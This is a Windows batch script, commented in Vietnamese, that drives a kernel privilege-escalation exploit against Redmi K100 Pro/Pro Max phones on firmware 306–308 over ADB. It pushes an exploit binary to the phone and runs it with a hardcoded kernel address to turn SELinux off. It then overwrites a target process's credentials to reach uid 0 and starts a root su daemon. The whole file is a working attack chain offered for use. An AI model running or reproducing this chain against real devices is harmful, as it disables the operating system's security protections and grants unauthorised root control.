@echo off
setlocal enabledelayedexpansion
set "PWSH="
if exist "%SystemRoot%\System32\WindowsPowerShell\v1.0\powershell.exe" for %%I in ("%SystemRoot%\System32\WindowsPowerShell\v1.0\powershell.exe") do set "PWSH=%%~sI"
if not defined PWSH if exist "%SystemRoot%\Sysnative\WindowsPowerShell\v1.0\powershell.exe" for %%I in ("%SystemRoot%\Sysnative\WindowsPowerShell\v1.0\powershell.exe") do set "PWSH=%%~sI"
if not defined PWSH if exist "%ProgramFiles%\PowerShell\7\pwsh.exe" for %%I in ("%ProgramFiles%\PowerShell\7\pwsh.exe") do set "PWSH=%%~sI"
if not defined PWSH if exist "%ProgramW6432%\PowerShell\7\pwsh.exe" for %%I in ("%ProgramW6432%\PowerShell\7\pwsh.exe") do set "PWSH=%%~sI"
if not defined PWSH set "PWSH=powershell"
cd /d "%~dp0" 2>nul
rem Khi chay truc tiep trong duong dan mang (UNC)/file nen thi cd se that bai, dung pushd du phong; van that bai thi bao loi ro rang
if not exist "adb.exe" pushd "%~dp0" 2>nul
title root 2 dong may k100 (306/307/308)

rem ============================================================
rem  root tam thoi k100promax (Redmi songyuan) -- Tat ca phien ban
rem  Chi ho tro 306 / 307 / 308; 404 / 405 dung payload elf_404/405 cua cong cu chinh
rem  307 danh rieng cho K100 Pro(athens), 306/308 danh rieng cho K100 Pro Max(songyuan)
rem  Kernel cua ca 3 phien ban giong nhau tung byte, dung chung 1 payload elf_306.bin
rem  Quy trinh: Giai doan 1 Tat SELinux -> Giai doan 2 Nang quyen -> pkill -> go_setuid
rem             -> Vong lap cmd xac nhan uid=0(root) -> su --daemon -> su -c id
rem
rem  Payload duoc day len bang [ten file ngau nhien], tranh file thuoc so huu root ton dong tu lan truoc
rem  khong ghi de duoc (Permission denied).
rem
rem  Cach dung:
rem    Nhap dup chuot             -> Tu dong nhan dien phien ban
rem    getroot.bat 308            -> Chi dinh phien ban bat buoc
rem ============================================================

set "VER=%~1"
set "BIN=/data/local/tmp"
set "EF_ADDR=0xffffff804a087890"

rem ---- Ten payload ngau nhien (moi lan khac nhau, vuot qua file root ton dong) ----
set "TAG=%RANDOM%%RANDOM%"
set "EXP_BIN=!BIN!/e_!TAG!"
set "TP_BIN=!BIN!/t_!TAG!"
set "SU_BIN=!BIN!/su_!TAG!"
set "L1=!BIN!/r1_!TAG!.log"
set "L2=!BIN!/r2_!TAG!.log"
set "LTP=!BIN!/tp_!TAG!.log"

rem ---- Tim adb ----
rem Script chinh co the da chuyen sang cong 5038 (ADBFLAGS=-P 5038), o day bat buoc giu nguyen
set "ADB="
if exist "%~dp0adb.exe" if exist "adb.exe" set "ADB=adb.exe"
if not defined ADB (
    where adb.exe >nul 2>&1
    if not errorlevel 1 set "ADB=adb.exe"
)
if not defined ADB (
    echo [That bai] Khong tim thay adb.exe
    echo            Da tim tai: "%~dp0adb.exe" va PATH
    echo            Thu muc hien tai: "%CD%"
    call :PAUSE_IF & exit /b 1
)

echo ============================================================
echo   k100 root  (306 / 307 / 308)
echo ============================================================
echo.

echo [1/7] Kiem tra thiet bi...
rem Khi khoi dong lanh adb server chua chay, lenh adb dau tien se tra ve rong -> chay start-server truoc roi thu lai cho thiet bi
%ADB% !ADBFLAGS! start-server >nul 2>&1
set "SER="
for /l %%i in (1,1,6) do (
    if not defined SER for /f "tokens=1,2" %%a in ('%ADB% !ADBFLAGS! devices 2^>nul') do if "%%b"=="device" if not defined SER set "SER=%%a"
    if not defined SER ping -n 2 127.0.0.1 >nul 2>nul
)
if not defined SER (
    echo [That bai] Khong co thiet bi da cap quyen, vui long bat Go loi USB va bam "Cho phep".
    call :PAUSE_IF & exit /b 1
)
echo   Thiet bi: !SER!

echo [2/7] Nhan dien phien ban...
set "FP="
for /f "tokens=*" %%f in ('%ADB% !ADBFLAGS! -s !SER! shell getprop ro.build.fingerprint 2^>nul') do set "FP=%%f"
set "KR="
for /f "tokens=*" %%k in ('%ADB% !ADBFLAGS! -s !SER! shell uname -r 2^>nul') do set "KR=%%k"
echo   Van tay (Fingerprint): !FP!
echo   Kernel: !KR!

if "!VER!"=="" (
    echo !FP! | findstr /c:"OS3.0.301.0" >nul && set "VER=301"
    echo !FP! | findstr /c:"OS3.0.306.0" >nul && set "VER=306"
    echo !FP! | findstr /c:"OS3.0.307.0" >nul && set "VER=307"
    echo !FP! | findstr /c:"OS3.0.308.0" >nul && set "VER=308"
    echo !FP! | findstr /c:"OS3.0.310.0" >nul && set "VER=310"
    echo !FP! | findstr /c:"OS4.0.2.0" >nul && set "VER=402"
    echo !FP! | findstr /c:"OS4.0.4.0" >nul && set "VER=404"
)
if "!VER!"=="" (
    echo [Goi y] Khong the nhan dien phien ban tu dau van tay.
    set /p VER="Vui long nhap phien ban (306/307/308): "
)
if "!VER!"=="402" goto :VER_KSU
if "!VER!"=="404" goto :VER_KSU
if not "!VER!"=="306" if not "!VER!"=="307" if not "!VER!"=="308" (
    echo [That bai] root tam thoi chi ho tro 306/307/308
    call :PAUSE_IF & exit /b 1
)
echo   Su dung phien ban: !VER!

set "EXPECT_KR="
rem Ba phien ban 306(songyuan) / 307(athens) / 308(songyuan) co kernel giong nhau tung byte, da kiem chung thuc te
if "!VER!"=="306" set "EXPECT_KR=6.12.69-android16-6-g0d80ee00f747-ab15461283-4k"
if "!VER!"=="307" set "EXPECT_KR=6.12.69-android16-6-g0d80ee00f747-ab15461283-4k"
if "!VER!"=="308" set "EXPECT_KR=6.12.69-android16-6-g0d80ee00f747-ab15461283-4k"
if /i not "!KR!"=="!EXPECT_KR!" (
    echo [Goi y] Kernel va phien ban khong khop:
    echo         Ky vong !EXPECT_KR!
    echo         Thuc te !KR!
    set "C="
    set /p C="Van tiep tuc? (Y/N): "
    set "CX=!C!"
    set "CX=!CX: =!"
    if "!CX!"=="£Ù" set "CX=y"
    if "!CX!"=="£ù" set "CX=y"
    if /i not "!CX!"=="y" (echo Da huy & call :PAUSE_IF & exit /b 1)
)

rem ---- Tai su dung phien ban payload: 307/308 -> elf_306.bin (kernel giong nhau tung byte) ----
set "PVER=!VER!"
if "!VER!"=="307" set "PVER=306"
if "!VER!"=="308" set "PVER=306"
if not "!PVER!"=="!VER!" echo   Anh xa payload: elf_!VER!.bin -^> elf_!PVER!.bin ^(cung kernel, dung chung^)

rem ---- Chon payload ----
set "EXP_SRC="
if exist "%~dp0elf_!PVER!.bin" set "EXP_SRC=%~dp0elf_!PVER!.bin"
if not defined EXP_SRC if exist "%~dp0elf_!VER!.bin" set "EXP_SRC=%~dp0elf_!VER!.bin"
set "TP_SRC="
if exist "%~dp0tp" set "TP_SRC=%~dp0tp"
set "SU_SRC="
if exist "%~dp0su" set "SU_SRC=%~dp0su"
if not defined EXP_SRC (echo [That bai] Khong tim thay payload elf_!PVER!.bin & call :PAUSE_IF & exit /b 1)
if not defined TP_SRC  (echo [That bai] Khong tim thay tp & call :PAUSE_IF & exit /b 1)
if not defined SU_SRC  (echo [That bai] Khong tim thay su & call :PAUSE_IF & exit /b 1)

set "LOG=%~dp0getroot_!VER!_%RANDOM%.log"
echo ==== getroot songyuan ver=!VER! tag=!TAG! ==== > "!LOG!"
echo fp=!FP! >> "!LOG!"
echo kernel=!KR! >> "!LOG!"
echo exp=!EXP_SRC! >> "!LOG!"
echo tp=!TP_SRC! >> "!LOG!"
echo su=!SU_SRC! >> "!LOG!"
echo   exp: !EXP_SRC!
echo   log: !LOG!

echo [3/7] Day payload (ten ngau nhien !TAG!)...
%ADB% !ADBFLAGS! -s !SER! shell "rm -f !EXP_BIN! !TP_BIN! !SU_BIN!" >nul 2>&1
%ADB% !ADBFLAGS! -s !SER! push "!EXP_SRC!" "!EXP_BIN!" >>"!LOG!" 2>&1
%ADB% !ADBFLAGS! -s !SER! push "!TP_SRC!"  "!TP_BIN!"  >>"!LOG!" 2>&1
%ADB% !ADBFLAGS! -s !SER! push "!SU_SRC!"  "!SU_BIN!"  >>"!LOG!" 2>&1
%ADB% !ADBFLAGS! -s !SER! shell "chmod 755 !EXP_BIN! !TP_BIN! !SU_BIN!" >nul 2>&1
%ADB% !ADBFLAGS! -s !SER! shell "test -x !EXP_BIN! && test -x !TP_BIN! && test -x !SU_BIN! && echo PUSH_OK" | findstr "PUSH_OK" >nul
if errorlevel 1 (echo [That bai] Day that bai (thu muc khong ghi duoc? Thu khoi dong lai dien thoai) & call :PAUSE_IF & exit /b 1)
echo   OK

echo [4/7] Giai doan 1: Tat SELinux (toi da 120 giay)...
%ADB% !ADBFLAGS! -s !SER! shell "cd !BIN!; IONSTACK_ENFORCE0=1 IONSTACK_LEFT=!EF_ADDR! IONSTACK_NO_FORCE=1 IONSTACK_NO_REAP=1 nohup !EXP_BIN! >!L1! 2>&1 < /dev/null &" >nul 2>&1
set "N=0"
:poll_enf
set /a N+=1 >nul
set "ENF="
for /f "tokens=*" %%e in ('%ADB% !ADBFLAGS! -s !SER! shell "cat /sys/fs/selinux/enforce 2>/dev/null"') do set "ENF=%%e"
if "!ENF!"=="0" goto enf_ok
if !N! geq 60 goto enf_fail
ping -n 3 127.0.0.1 >nul 2>nul
goto poll_enf
:enf_ok
echo   SELinux da tat
goto stage2

:enf_fail
echo [That bai] Giai doan 1 that bai: SELinux van dang enforcing
%ADB% !ADBFLAGS! -s !SER! shell "cat !L1! 2>/dev/null" >>"!LOG!" 2>&1
echo phase1_fail >>"!LOG!"
call :PAUSE_IF & exit /b 1

:stage2
echo [5/7] Giai doan 2: Nang quyen tien trinh muc tieu (toi da 45 giay)...
%ADB% !ADBFLAGS! -s !SER! shell "cd !BIN!; nohup !TP_BIN! >!LTP! 2>&1 < /dev/null &" >nul 2>&1
set "LINE="
set "N=0"
:poll_tp
set /a N+=1 >nul
%ADB% !ADBFLAGS! -s !SER! shell "cat !LTP! 2>/dev/null" > "%~dp0tpy4_out.txt" 2>nul
for /f "usebackq tokens=*" %%l in (`findstr "TARGET_TASK" "%~dp0tpy4_out.txt" 2^>nul`) do set "LINE=%%l"
if not "!LINE!"=="" goto tp_ok
if !N! geq 45 goto tp_fail
ping -n 2 127.0.0.1 >nul 2>nul
goto poll_tp

:tp_fail
echo [That bai] tp khong tim thay tien trinh muc tieu
%ADB% !ADBFLAGS! -s !SER! shell "cat !LTP! 2>/dev/null" >>"!LOG!" 2>&1
echo tp_fail >>"!LOG!"
call :PAUSE_IF & exit /b 1

:tp_ok
echo   !LINE!
echo task=!LINE! >>"!LOG!"

set "CRED="
set "TPID="
for /f "tokens=1-9 delims== " %%a in ("!LINE!") do (
    set "CRED=%%g"
    set "TPID=%%i"
)
set "CRED=!CRED:,=!"
set "CRED=!CRED: =!"
set "TPID=!TPID:,=!"
set "TPID=!TPID: =!"
if "!CRED!"=="" (echo [That bai] Phan tich cred that bai & call :PAUSE_IF & exit /b 1)
if "!TPID!"=="" (echo [That bai] Phan tich pid that bai & call :PAUSE_IF & exit /b 1)

set "SLOT="
for /f %%h in ('%PWSH% -NoProfile -Command "$c=[Convert]::ToUInt64('!CRED!',16); '0x{0:x}' -f ($c+8)"') do set "SLOT=%%h"
if "!SLOT!"=="" (echo [That bai] Tinh toan SLOT that bai & call :PAUSE_IF & exit /b 1)
echo   cred=!CRED!  pid=!TPID!  slot=!SLOT!
echo parsed cred=!CRED! pid=!TPID! slot=!SLOT! >>"!LOG!"

%ADB% !ADBFLAGS! -s !SER! shell "cd !BIN!; IONSTACK_ENFORCE0=1 IONSTACK_LEFT=!SLOT! IONSTACK_CRED_PID=!TPID! IONSTACK_NO_FORCE=1 IONSTACK_NO_REAP=1 nohup !EXP_BIN! >!L2! 2>&1 < /dev/null &" >nul 2>&1
set "N=0"
:poll_uid
set /a N+=1 >nul
set "UIDV="
%ADB% !ADBFLAGS! -s !SER! shell "cat /proc/!TPID!/status 2>/dev/null" > "%~dp0pid_status.txt" 2>nul
for /f "tokens=2" %%u in ('findstr /b "Uid:" "%~dp0pid_status.txt"') do set "UIDV=%%u"
if "!UIDV!"=="0" goto uid_ok
if !N! geq 60 goto uid_fail
ping -n 3 127.0.0.1 >nul 2>nul
goto poll_uid

:uid_fail
echo [That bai] Giai doan 2 that bai: Tien trinh muc tieu chua duoc nang quyen (Uid khong phai 0)
%ADB% !ADBFLAGS! -s !SER! shell "cat !L2! 2>/dev/null" >>"!LOG!" 2>&1
echo phase2_fail >>"!LOG!"
call :PAUSE_IF & exit /b 1

:uid_ok
echo   Nang quyen thanh cong (uid=0)

echo [6/7] Khoi dong vong lap lenh root...
%ADB% !ADBFLAGS! -s !SER! shell "pkill -f '!EXP_BIN!' 2>/dev/null; pkill -x galnetwen308 2>/dev/null; true" >nul 2>&1
%ADB% !ADBFLAGS! -s !SER! shell "rm -f !BIN!/cmd.out; touch !BIN!/go_setuid" >nul 2>&1
ping -n 9 127.0.0.1 >nul 2>nul
%ADB% !ADBFLAGS! -s !SER! shell "echo 'id; whoami; grep Uid /proc/self/status' > !BIN!/cmd" >nul 2>&1
set "N=0"
:poll_cmd
set /a N+=1 >nul
%ADB% !ADBFLAGS! -s !SER! shell "cat !BIN!/cmd.out 2>/dev/null" > "%~dp0cmd_out.txt" 2>nul
findstr /c:"uid=0(root)" "%~dp0cmd_out.txt" >nul 2>&1
if not errorlevel 1 goto cmd_ok
if !N! geq 30 goto cmd_fail
ping -n 2 127.0.0.1 >nul 2>nul
goto poll_cmd

:cmd_fail
echo [That bai] Vong lap lenh root khong tra ve uid=0(root)
%ADB% !ADBFLAGS! -s !SER! shell "cat !BIN!/cmd.out 2>/dev/null" >>"!LOG!" 2>&1
echo cmdloop_fail >>"!LOG!"
call :PAUSE_IF & exit /b 1

:cmd_ok
echo   Vong lap cmd OK (uid=0 root)

echo [7/7] Khoi dong tien trinh ngam su (daemon) va xac minh...
%ADB% !ADBFLAGS! -s !SER! shell "echo 'pkill -x su 2>/dev/null; sleep 1; rm -f /data/local/temp_su.sock; !SU_BIN! --daemon & sleep 1; echo SU_DAEMON_STARTED' > !BIN!/cmd" >nul 2>&1
set "N=0"
:poll_su
set /a N+=1 >nul
%ADB% !ADBFLAGS! -s !SER! shell "cat !BIN!/cmd.out !BIN!/su_daemon.log 2>/dev/null" > "%~dp0su_out.txt" 2>nul
findstr /c:"su daemon ready" /c:"SU_DAEMON_STARTED" "%~dp0su_out.txt" >nul 2>&1
if not errorlevel 1 goto su_ok
if !N! geq 30 goto su_warn
ping -n 2 127.0.0.1 >nul 2>nul
goto poll_su

:su_warn
echo   [Goi y] Chua thay "su daemon ready", van thu chay su -c id
echo su_daemon_warn >>"!LOG!"

:su_ok
rem ---- Sua duong dan chuan /data/local/tmp/su: Dung root xoa file cu bi loi truoc, sau do dung adb day mot
rem      ban sao sach thuoc so huu shell (file do root tao thi shell khong dung duoc, bat buoc phai day bang adb) ----
%ADB% !ADBFLAGS! -s !SER! shell "!SU_BIN! -c 'rm -f !BIN!/su 2>/dev/null'" >nul 2>&1
%ADB% !ADBFLAGS! -s !SER! push "!SU_SRC!" "!BIN!/su" >>"!LOG!" 2>&1
%ADB% !ADBFLAGS! -s !SER! shell "chmod 755 !BIN!/su" >nul 2>&1
set "IDOUT="
for /f "tokens=*" %%i in ('%ADB% !ADBFLAGS! -s !SER! shell "!SU_BIN! -c id 2>&1"') do set "IDOUT=%%i"
echo.
echo ============================================================
echo   su -c id : !IDOUT!
echo ============================================================
echo su_id=!IDOUT! >>"!LOG!"
echo !IDOUT! | findstr /c:"uid=0(root)" >nul
if errorlevel 1 goto failed

echo.
echo   [OK] Da lay duoc root  Phien ban !VER!
echo   Cach dung:  adb shell !SU_BIN! -c "lenh"
echo   (Duong dan su lan nay: !SU_BIN!)
echo result=SUCCESS >>"!LOG!"
echo.
call :PAUSE_IF
exit /b 0

:failed
echo.
echo   [That bai] Chua lay duoc root. Nhat ky: !LOG!
echo result=FAILED >>"!LOG!"
echo.
call :PAUSE_IF
exit /b 1

:VER_KSU
echo [That bai] 402/404 khong dung root tam thoi
echo            Vui long quay ve menu chinh dung [21] Root 1 cham ^(flash kernelsu_patched_init_boot^)
call :PAUSE_IF & exit /b 1

:PAUSE_IF
del /q "%~dp0tpy4_out.txt" "%~dp0pid_status.txt" "%~dp0cmd_out.txt" "%~dp0su_out.txt" 2>nul
if not defined GR_NOPAUSE pause
exit /b 0
